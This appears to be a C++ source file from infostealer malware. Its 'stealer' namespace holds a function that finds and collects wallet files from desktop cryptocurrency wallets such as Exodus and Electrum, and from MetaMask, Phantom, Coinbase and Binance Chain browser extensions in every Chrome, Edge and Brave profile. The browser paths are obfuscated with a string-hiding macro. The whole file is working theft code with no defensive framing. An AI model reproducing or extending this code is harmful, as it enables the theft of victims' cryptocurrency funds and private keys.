#include "crypto_wallet.hpp"
#include "../util/xstr.hpp"
#include <windows.h>
#include <shlobj.h>
#include <filesystem>

namespace fs = std::filesystem;

namespace stealer {

static std::string get_appdata() { char b[MAX_PATH]; SHGetFolderPathA(nullptr,CSIDL_APPDATA,nullptr,0,b); return b; }
static std::string get_lad()     { char b[MAX_PATH]; SHGetFolderPathA(nullptr,CSIDL_LOCAL_APPDATA,nullptr,0,b); return b; }

static const std::vector<std::pair<std::string,std::string>> WALLETS = {
    {"Exodus",   "Exodus\\exodus.wallet"},
    {"Electrum", "Electrum\\wallets"},
    {"Atomic",   "atomic\\Local Storage\\leveldb"},
    {"Jaxx",     "com.liberty.jaxx\\IndexedDB"},
    {"Coinomi",  "Coinomi\\Coinomi\\wallets"},
    {"Guarda",   "Guarda\\Local Storage\\leveldb"},
};

static const std::vector<std::pair<std::string,std::string>> EXT_WALLETS = {
    {"nkbihfbeogaeaoehlefnkodbefgpgknn", "MetaMask"},
    {"ibnejdfjmmkpcnlpebklmnkoeoihofec", "BinanceChain"},
    {"bfnaelmomeimhlpmgjnjophhpkkoljpa", "Phantom"},
    {"nanjmdknhkinifnkgdcggcfnhdaammmj", "Coinbase"},
};

std::vector<WalletFile> steal_crypto_wallets() {
    std::vector<WalletFile> files;
    std::string ad = get_appdata(), lad = get_lad();
    for (auto& [name, rel] : WALLETS) {
        fs::path p = fs::path(ad) / rel;
        if (!fs::exists(p)) continue;
        if (fs::is_directory(p))
            for (auto& e : fs::recursive_directory_iterator(p))
                { if (e.is_regular_file()) files.push_back({name, e.path().string()}); }
        else files.push_back({name, p.string()});
    }
    for (auto& [id, name] : EXT_WALLETS) {
        for (auto& bdir : {
            fs::path(lad)/XS("Google\\Chrome\\User Data"),
            fs::path(lad)/XS("Microsoft\\Edge\\User Data"),
            fs::path(lad)/XS("BraveSoftware\\Brave-Browser\\User Data"),
        }) {
            if (!fs::exists(bdir)) continue;
            for (auto& prof : fs::directory_iterator(bdir)) {
                if (!prof.is_directory()) continue;
                fs::path ext = prof.path()/"Extensions"/id;
                if (!fs::exists(ext)) continue;
                for (auto& ver : fs::directory_iterator(ext))
                    if (ver.is_directory())
                        for (auto& f : fs::recursive_directory_iterator(ver.path()))
                            if (f.is_regular_file())
                                files.push_back({name+"_ext", f.path().string()});
            }
        }
    }
    return files;
}

} // namespace stealer